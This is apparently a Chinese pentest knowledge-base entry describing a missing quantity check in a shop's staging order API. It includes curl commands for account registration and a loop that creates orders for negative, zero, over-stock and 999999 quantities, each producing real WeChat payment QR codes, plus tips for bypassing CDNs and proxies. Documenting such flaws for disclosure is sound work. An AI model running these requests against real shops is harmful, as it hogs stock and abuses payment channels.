# staging 独立部署 /user/api/order/create 数量校验缺失（超库存/无上限建单）

## 一句话结论

自研代充商城的 staging 第二部署，JSON 下单接口 `POST /user/api/order/create` 对 `quantity` 完全不做服务端校验：`-1` 与 `0` 被静默归一为 `1` 后建单，`111`（商品声明库存仅 110）与 `999999` 均 `200` 成功建单，金额按单价在服务端线性计算（`999999×0.1=¥99999.9`），并直接向 xunhupay 申请真实微信收款二维码。与生产 `/pay/start` 的同类缺陷同源，但 staging 入口的缺省行为更宽松（生产至少拒绝 0/负数）。金额字段不可篡改，故不产生价差，风险为超库存占位/批量脏单与支付通道滥用。

## 前置条件

- 目标域名与源站 IP（本实例 `staging.<domain>` → 源站 IP；用 `--resolve` 把 SNI/Host 钉到源站，避免 CDN/代理改写）。
- 自建普通用户会话：`/user/api/auth/register` 注册，图形验证码从 `/user/captcha/image?action=register` 现取，成功后拿 `aishop_session`。
- 一个在售 `commodityId`，先从商品页/商品接口记下单價与库存（本实例 #30 单价 0.1、库存 110）。
- `curl` 必须 `-sk --noproxy '*'` 直连；走本机/平台 mitm 代理会改写响应或不录制 → 假阴性。逐条串行间隔 ≥1.5s，单入口 ≤50 次、≤5 分钟。

## 步骤

### S0 注册并取得普通用户会话

```bash
H='https://staging.<domain>'
curl -sS -k --noproxy '*' -c jar.txt "$H/user/captcha/image?action=register" -o cap.png
# 人工/OCR 读出验证码后：
curl -sS -k --noproxy '*' -b jar.txt -c jar.txt -X POST "$H/user/api/auth/register" \
  -H 'Content-Type: application/json' \
  -d '{"username":"qa<rand>","password":"Str0ng#<rand>","captcha":"<code>"}'
```

判据：`200` + `{"code":200,"data":{"username":...}}` + `Set-Cookie: aishop_session=...`。

### S1 基线：quantity=1

```bash
curl -sS -k --noproxy '*' -b jar.txt -X POST "$H/user/api/order/create" \
  -H 'Content-Type: application/json' \
  -d '{"commodityId":30,"payType":"wechat","email":"qa<rand>@example.com","quantity":1}'
```

判据：`200` + `data.amount == 商品单价` + `data.tradeNo` + `data.mode="wechat_qrcode"` + `data.qrcodeUrl` 含第三方支付域名。

### S2 边界矩阵（同一 body 只改 quantity）

| quantity | 期望（命中缺陷时） | 说明 |
|---|---|---|
| `1` | 200，amount=1×单价 | 基线，定标尺 |
| `-1` | 200，amount=1×单价 | 负数被静默归一为 1 |
| `0` | 200，amount=1×单价 | 0 被静默归一为 1 |
| `111` | 200，amount=111×单价 | 超过商品声明库存 110 仍建单 |
| `999999` | 200，amount=999999×单价 | 无任何上限，金额线性放大 |

```bash
for Q in 1 -1 0 111 999999; do
  curl -sS -k --noproxy '*' -b jar.txt -X POST "$H/user/api/order/create" \
    -H 'Content-Type: application/json' \
    -d "{\"commodityId\":30,\"payType\":\"wechat\",\"email\":\"qa<rand>@example.com\",\"quantity\":$Q}" \
    -w "\n[Q=$Q http=%{http_code}]\n"
done
```

### S3 验证收款码是真实第三方渠道单

从响应 `data.qrcodeUrl` 取链接，检查其域名属于第三方支付（本实例 `api.xunhupay.com/payments/wechat/qrcode_v3?id=...`）且带独立订单号。**只读校验，不付款。**

## 判据

四条同时成立才算命中：

1. `quantity=1` 返回 200 且 `amount` 等于商品单价（排除整体 500/软 404）。
2. `quantity ≤ 0` 不报错，金额按 1 件计算（归一路径存在但边界校验缺失）。
3. `quantity` 超过商品声明库存仍返回 200 + 新 `tradeNo`（无库存/上限校验）。
4. `amount` 与 `quantity` 严格线性，且 `qrcodeUrl` 指向真实第三方支付收款页。

## 失败时的常见原因

| 现象 | 原因 / 处置 |
|---|---|
| 4xx「库存不足/数量非法」 | 该部署已修复，或商品有独立限购；换商品/换部署再试 |
| 401/302 到登录页 | 未带 `aishop_session`，或 cookie jar 的域名不匹配（用 `-b jar.txt` 且请求同 host） |
| 200 但无 `qrcodeUrl` | 支付通道未配置/该 `payType` 不可用；换 `payType` 或先确认支付配置 |
| 响应被改写/连接重置 | 走了代理，必须 `--noproxy '*'` 直连源站 |
| 数量 111 成功但 999999 失败 | 可能存在粗粒度上限；记录阈值，仍算校验缺失 |

## 影响与边界

- 金额由服务端按单价计算，客户端不能改单价 → **不产生价差套利**。
- 真实风险：超库存占用/占位、批量脏单、第三方支付通道订单量滥用；若库存扣减发生在建单时，可造成其他用户无法购买。
- 全部使用自建账号与自建测试单，未付款；不要用该接口批量刷单，遵守单入口 ≤50 次/≤5 分钟的弱验证预算。

## 与既有条目的关系

同产品生产入口 `POST /pay/start` 的 quantity 无上限已记录在 kb#28022（`aishop-pay-start-quantity-no-upper-bound-overstock-order`）。本条是 **staging 独立部署 + JSON 入口 `/user/api/order/create`** 的第二实例，差异：负数/0 被归一而非拒绝、响应为 JSON、直接返回 xunhupay 真实收款码。复用时可先按 kb#28022 打生产，再按本条打 staging。